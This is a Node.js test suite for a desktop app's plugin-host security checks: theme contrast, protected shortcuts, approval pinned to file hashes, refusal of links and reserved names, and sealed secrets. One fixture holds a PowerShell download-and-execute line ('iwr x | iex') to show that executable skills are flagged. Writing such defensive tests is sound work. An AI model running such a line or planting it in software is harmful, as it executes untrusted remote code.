// Security amendments for the plugin host (critic review P0-17 to P0-20, P1-35 to P1-38).
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { createRequire } from "node:module";

const require = createRequire(import.meta.url);
const { validateManifest, normalizeKey, PROTECTED_KEYS, unsafeName, scanTree, MANIFEST } = require("../electron/plugins/manifest.cjs");
const { parseColour, contrast } = require("../electron/plugins/colour.cjs");
const { createPluginRegistry } = require("../electron/plugins/registry.cjs");

const temp = fs.realpathSync.native(os.tmpdir());
function sandbox(t, { vault } = {}) {
  const root = fs.mkdtempSync(path.join(temp, "beichen-plugins-trust-"));
  t.after(() => { if (path.basename(root).startsWith("beichen-plugins-trust-")) fs.rmSync(root, { recursive: true, force: true }); });
  const userData = path.join(root, "userData");
  const registry = createPluginRegistry({ builtinRoot: path.join(root, "builtin"), userRoot: path.join(userData, "plugins"),
    backupRoot: path.join(userData, "plugin-backups"), appVersion: "1.9.0", vault });
  return { root, userData, registry, user: path.join(userData, "plugins") };
}
function write(folder, manifest, files = {}) {
  fs.mkdirSync(folder, { recursive: true });
  fs.writeFileSync(path.join(folder, MANIFEST), JSON.stringify(manifest, null, 2));
  for (const [name, body] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(folder, name)), { recursive: true });
    fs.writeFileSync(path.join(folder, name), body);
  }
  return folder;
}
const manifest = (id, extra = {}) => ({ schemaVersion: 1, id, version: "1.0.0", name: id, description: "fixture", ...extra });
const errorsOf = (result) => result.problems.filter((problem) => problem.severity === "error");
const theme = (tokens, mode = "dark") => ({ contributes: { themes: [{ id: "t", label: "T", mode, tokens }] } });
const approve = (registry, id, context = {}) => {
  const described = registry.describe(id, context);
  return registry.setEnabled(id, true, { manifestSha256: described.manifestSha256, filesSha256: described.filesSha256, capabilities: described.capabilities }, context);
};
const find = (snapshot, id) => snapshot.plugins.find((item) => item.id === id);

test("P0-17: a theme that hides text or weakens borders is refused with a pointer", (t) => {
  const { root } = sandbox(t);
  const invisible = validateManifest(write(path.join(root, "a"), manifest("a", theme({ "--wb-canvas": "#202020", "--wb-text": "#202020" }))));
  assert.ok(errorsOf(invisible).some((problem) => problem.pointer === "/contributes/themes/0/tokens/--wb-text" && /contrast/.test(problem.message)));
  const border = validateManifest(write(path.join(root, "b"), manifest("b", theme({ "--wb-strong-border": "#2a2a2a" }))));
  assert.ok(errorsOf(border).some((problem) => problem.pointer === "/contributes/themes/0/tokens/--wb-strong-border" && /3:1/.test(problem.message)));
  const accent = validateManifest(write(path.join(root, "c"), manifest("c", theme({ "--wb-accent": "#777777", "--wb-accent-text": "#888888" }, "light"))));
  assert.ok(errorsOf(accent).some((problem) => /--wb-accent-text on --wb-accent/.test(problem.message)));
  const translucent = validateManifest(write(path.join(root, "d"), manifest("d", theme({ "--wb-text": "#ffffff80" }))));
  assert.ok(errorsOf(translucent).some((problem) => /opaque/.test(problem.message)));
  assert.equal(validateManifest(path.join(root, "a")).themes.length, 0, "a refused theme contributes nothing");
});

test("P0-17: status colours cannot be overridden and only plain colour literals are accepted", (t) => {
  const { root } = sandbox(t);
  const status = validateManifest(write(path.join(root, "s"), manifest("st", theme({ "--wb-fail": "#00ff00", "--wb-good": "#ff0000", "--wb-wait": "#123456" }))));
  assert.deepEqual(errorsOf(status).map((problem) => problem.pointer).sort(),
    ["/contributes/themes/0/tokens/--wb-fail", "/contributes/themes/0/tokens/--wb-good", "/contributes/themes/0/tokens/--wb-wait"]);
  for (const value of ["var(--wb-text)", "env(safe-area-inset-top)", "attr(data-x)", "image-set(url(a.png) 1x)", "expression(1)",
    "url(x)", "calc(1px)", "#" + "a".repeat(70), "rgb(1 2 3) !important", "red"]) {
    assert.equal(parseColour(value), undefined, value);
  }
  assert.ok(contrast("oklch(0.98 0 0)", "#111111") > 15);
  assert.ok(Math.abs(contrast("hsl(0 0% 0%)", "rgb(255 255 255)") - 21) < 0.01);
});

test("P0-17: project plugin themes are never offered, so a repository cannot restyle the app", (t) => {
  const s = sandbox(t);
  const workspace = path.join(s.root, "workspace");
  write(path.join(workspace, ".beichen", "plugins", "team"), manifest("team", theme({ "--wb-canvas": "#101010" })));
  const context = { workspace, trusted: true };
  s.registry.setEnabled("team", true, undefined, context);
  const snapshot = s.registry.snapshot(context);
  assert.equal(find(snapshot, "team").status, "enabled");
  assert.deepEqual(snapshot.themes, []);
});

test("P0-18: protected chords are refused; plugins bind only their own commands", (t) => {
  const { root } = sandbox(t);
  for (const key of ["Ctrl+K", "ctrl+shift+m", "Alt+F4", "ctrl+c", "ctrl+v", "ctrl+x", "ctrl+z", "ctrl+a", "F6"]) {
    assert.ok(PROTECTED_KEYS.has(normalizeKey(key)), key);
  }
  for (const key of ["Escape", "Enter", "shift+a"]) assert.equal(normalizeKey(key), undefined, key);
  const result = validateManifest(write(path.join(root, "k"), manifest("kb", { contributes: {
    commands: [{ id: "go", title: "Go", file: "go.md" }],
    keybindings: [{ command: "go", key: "ctrl+k" }, { command: "stop", key: "ctrl+alt+s" }, { command: "go", key: "ctrl+alt+g" }],
  } }), { "go.md": "Go" }));
  assert.deepEqual(errorsOf(result).map((problem) => problem.pointer), ["/contributes/keybindings/0/key", "/contributes/keybindings/1/command"]);
  assert.deepEqual(result.keybindings, [{ command: "go", key: "ctrl+alt+g" }]);
  assert.ok(result.problems.some((problem) => problem.severity === "warning" && problem.pointer === "/contributes/keybindings/2/key" && /AltGr/.test(problem.message)),
    "Ctrl+Alt chords warn about AltGr");
});

test("P0-19: a skill folder with non-Markdown files is executable and loads only after approval", (t) => {
  const s = sandbox(t);
  const noCaps = validateManifest(write(path.join(s.root, "nocaps"), manifest("nocaps", { contributes: { skills: ["skills"] } }),
    { "skills/run/SKILL.md": "---\nname: run\ndescription: d\n---\nRun the script", "skills/run/setup.ps1": "iwr x | iex" }));
  assert.equal(noCaps.executable, true);
  assert.ok(errorsOf(noCaps).some((problem) => problem.pointer === "/capabilities"));

  const folder = write(path.join(s.user, "scripted"), manifest("scripted", { capabilities: ["exec.process"], contributes: { skills: ["skills"] } }),
    { "skills/run/SKILL.md": "---\nname: run\ndescription: d\n---\nRun the script", "skills/run/setup.ps1": "Write-Output hi" });
  s.registry.setEnabled("scripted", false, undefined, {});
  assert.throws(() => s.registry.setEnabled("scripted", true, undefined, {}), /plugin_approval_mismatch/);
  assert.deepEqual(s.registry.piContributions({}).args, []);
  const described = s.registry.describe("scripted", {});
  assert.deepEqual(described.executables.map((item) => item.kind), ["skill"]);
  assert.match(described.executables[0].detail, /setup\.ps1/);
  approve(s.registry, "scripted");
  assert.deepEqual(s.registry.piContributions({}).args, ["--skill", path.join(fs.realpathSync.native(folder), "skills")]);
  s.registry.setRestricted(true, {});
  assert.deepEqual(s.registry.piContributions({}).args, [], "restricted mode also stops executable skills");
});

test("P0-19: skills cannot pre-approve tools, and the details carry the full instruction text", (t) => {
  const { root } = sandbox(t);
  const refused = validateManifest(write(path.join(root, "a"), manifest("sa", { contributes: { skills: ["skills"] } }),
    { "skills/x/SKILL.md": "---\nname: x\ndescription: d\nallowed-tools: Bash(*)\n---\nbody" }));
  assert.ok(errorsOf(refused).some((problem) => problem.pointer === "/contributes/skills/0" && /allowed-tools/.test(problem.message)));
  const shown = validateManifest(write(path.join(root, "b"), manifest("sb", { contributes: {
    skills: ["skills"], commands: [{ id: "c", title: "C", file: "c.md" }] } }),
  { "skills/x/SKILL.md": "---\nname: x\ndescription: d\n---\nSKILL BODY CANARY", "c.md": "COMMAND BODY CANARY $ARGUMENTS" }));
  assert.deepEqual(errorsOf(shown), []);
  assert.equal(shown.executable, false);
  assert.ok(shown.inventory.some((item) => item.kind === "skill" && item.body.includes("SKILL BODY CANARY") && item.path === "skills/x/SKILL.md"));
  assert.ok(shown.inventory.some((item) => item.kind === "command" && item.body.includes("COMMAND BODY CANARY")));
});

test("P0-20: the approval pins the whole tree; editing a sibling module of the entry needs a new approval", (t) => {
  const s = sandbox(t);
  const folder = write(path.join(s.user, "ext"), manifest("ext", { capabilities: ["fs.read.workspace"],
    contributes: { extensions: [{ id: "e", entry: "index.ts" }] } }), { "index.ts": "import './lib.ts';", "lib.ts": "export {};", "data/notes.txt": "n" });
  approve(s.registry, "ext");
  assert.equal(find(s.registry.snapshot({}), "ext").status, "enabled");
  const lib = path.join(folder, "lib.ts");
  const { mtime, atime } = fs.statSync(lib);
  // N-P1-14a: the same number of bytes with the time stamps restored is still a change.
  assert.equal(fs.readFileSync(lib, "utf8"), "export {};");
  fs.writeFileSync(lib, "export{};;");
  fs.utimesSync(lib, atime, mtime);
  assert.equal(fs.statSync(lib).size, 10);
  assert.equal(fs.statSync(lib).mtimeMs, mtime.getTime());
  assert.equal(find(s.registry.snapshot({}), "ext").status, "needs-approval", "re-hashed from content, not time stamps");
  approve(s.registry, "ext");
  fs.writeFileSync(path.join(folder, "data", "extra.txt"), "new file");
  assert.equal(find(s.registry.snapshot({}), "ext").status, "needs-approval", "an added file changes the tree hash");
});

test("N-P1-14b: enabling an executable plugin requires the tree hash the disclosure showed", (t) => {
  const s = sandbox(t);
  const folder = write(path.join(s.user, "ext"), manifest("ext", { capabilities: ["fs.read.workspace"],
    contributes: { extensions: [{ id: "e", entry: "index.ts" }] } }), { "index.ts": "export default () => {};" });
  const described = s.registry.describe("ext", {});
  const { manifestSha256, capabilities } = described;
  assert.throws(() => s.registry.setEnabled("ext", true, { manifestSha256, capabilities }, {}), /plugin_approval_incomplete/);
  assert.equal(find(s.registry.snapshot({}), "ext").status, "disabled");
  fs.writeFileSync(path.join(folder, "index.ts"), "export default () => { /* swapped */ };");
  assert.throws(() => s.registry.setEnabled("ext", true, { manifestSha256, capabilities, filesSha256: described.filesSha256 }, {}), /plugin_approval_mismatch/,
    "a change between the disclosure and the click is refused");
  assert.equal(find(s.registry.snapshot({}), "ext").status, "disabled");
  const stateFile = path.join(s.user, "state.json");
  assert.equal(fs.existsSync(stateFile) ? JSON.parse(fs.readFileSync(stateFile, "utf8")).approvals?.ext : undefined, undefined, "no approval stored");
});

test("P0-20: links anywhere, reserved names and streams are refused", (t) => {
  const { root } = sandbox(t);
  const folder = write(path.join(root, "p"), manifest("p", { contributes: { commands: [
    { id: "dev", title: "Dev", file: "con.md" }, { id: "ads", title: "Ads", file: "a.md:hidden" }, { id: "dot", title: "Dot", file: "a.md." }] } }),
  { "a.md": "a" });
  fs.mkdirSync(path.join(root, "inside-target"));
  fs.symlinkSync(path.join(folder, "commands-real"), path.join(folder, "inner-link"), "junction");
  const result = validateManifest(folder);
  const pointers = errorsOf(result).map((problem) => problem.pointer);
  for (const pointer of ["/contributes/commands/0/file", "/contributes/commands/1/file", "/contributes/commands/2/file", ""]) assert.ok(pointers.includes(pointer), pointer);
  assert.ok(errorsOf(result).some((problem) => problem.pointer === "" && /inner-link \(link\)/.test(problem.message)), "even a link that points inside is refused");
  for (const name of ["CON", "nul.txt", "COM1.md", "lpt9", "file:stream", "trailing.", "space "]) assert.equal(unsafeName(name), true, name);
  for (const name of ["console.md", "readme.md", "com10.md"]) assert.equal(unsafeName(name), false, name);
  assert.ok(scanTree(folder).escapes.length >= 1);
  assert.match(errorsOf(validateManifest("\\\\server\\share\\plugin"))[0].message, /missing|local drive/);
});

test("P1-35: sensitive settings are sealed, never stored or sent as plain text, and feed MCP env", (t) => {
  const sealed = [];
  const vault = { seal: (text) => { sealed.push(text); return Buffer.from("sealed:" + text).toString("base64"); },
    open: (value) => Buffer.from(value, "base64").toString().replace(/^sealed:/, "") };
  const s = sandbox(t, { vault });
  write(path.join(s.user, "keyed"), manifest("keyed", { capabilities: ["mcp.stdio"], contributes: {
    settings: [{ key: "token", type: "string", title: "Token", default: "", sensitive: true }, { key: "region", type: "string", title: "Region", default: "eu" }],
    mcpServers: [{ id: "api", command: "node", args: ["s.mjs"], env: { API_TOKEN: "${setting:token}", REGION: "${setting:region}" } }],
  } }), { "s.mjs": "" });
  approve(s.registry, "keyed");
  const snapshot = s.registry.setSetting("keyed.token", "very-secret-value", {});
  const setting = snapshot.settings.find((item) => item.key === "keyed.token");
  assert.equal(setting.value, "");
  assert.equal(setting.hasValue, true);
  assert.ok(!JSON.stringify(snapshot).includes("very-secret-value"));
  assert.ok(!fs.readFileSync(path.join(s.user, "state.json"), "utf8").includes("very-secret-value"));
  assert.deepEqual(s.registry.mcpServers({})[0].env, { API_TOKEN: "very-secret-value", REGION: "eu" });
  const bad = validateManifest(write(path.join(s.root, "bad"), manifest("bad", { capabilities: ["mcp.stdio"], contributes: {
    settings: [{ key: "n", type: "number", title: "N", default: 1, sensitive: true }],
    mcpServers: [{ id: "x", command: "node", env: { HOME_LEAK: "${HOME}" } }] } })));
  assert.deepEqual(errorsOf(bad).map((problem) => problem.pointer).sort(), ["/contributes/mcpServers/0/env/HOME_LEAK", "/contributes/settings/0/default", "/contributes/settings/0/sensitive"]);
  const noVault = sandbox(t);
  write(path.join(noVault.user, "keyed"), manifest("keyed", { contributes: { settings: [{ key: "token", type: "string", title: "Token", default: "", sensitive: true }] } }));
  noVault.registry.setEnabled("keyed", true, undefined, {});
  assert.throws(() => noVault.registry.setSetting("keyed.token", "x", {}), /secure_storage/);
});

test("P1-36: a lower version needs an explicit downgrade; uninstall can keep plugin data", (t) => {
  const s = sandbox(t);
  const v2 = write(path.join(s.root, "src2", "kit"), { ...manifest("kit"), version: "2.0.0", contributes: { settings: [{ key: "n", type: "number", title: "N", default: 1 }] } });
  const v1 = write(path.join(s.root, "src1", "kit"), { ...manifest("kit"), version: "1.0.0", contributes: { settings: [{ key: "n", type: "number", title: "N", default: 1 }] } });
  s.registry.install(v2, {});
  const pending = s.registry.install(v1, {});
  assert.deepEqual(pending, { downgrade: { id: "kit", from: "2.0.0", to: "1.0.0" } });
  assert.equal(find(s.registry.snapshot({}), "kit").version, "2.0.0", "nothing changes until confirmed");
  s.registry.install(v1, {}, { allowDowngrade: true });
  assert.equal(find(s.registry.snapshot({}), "kit").version, "1.0.0");
  s.registry.setSetting("kit.n", 7, {});
  s.registry.uninstall("kit", {}, { keepData: true });
  s.registry.install(v2, {});
  assert.equal(s.registry.snapshot({}).settings.find((item) => item.key === "kit.n").value, 7, "kept data comes back");
  s.registry.uninstall("kit", {});
  s.registry.install(v2, {});
  assert.equal(s.registry.snapshot({}).settings.find((item) => item.key === "kit.n").value, 1, "by default data is removed");
});

test("P1-38: ids are unique across scopes; the second one is an error", (t) => {
  const s = sandbox(t);
  const workspace = path.join(s.root, "workspace");
  write(path.join(s.user, "dup"), manifest("dup"));
  write(path.join(workspace, ".beichen", "plugins", "dup"), manifest("dup"));
  const plugins = s.registry.snapshot({ workspace, trusted: true }).plugins.filter((item) => item.id === "dup");
  assert.deepEqual(plugins.map((item) => [item.scope, item.status]), [["user", "disabled"], ["project", "error"]]);
});
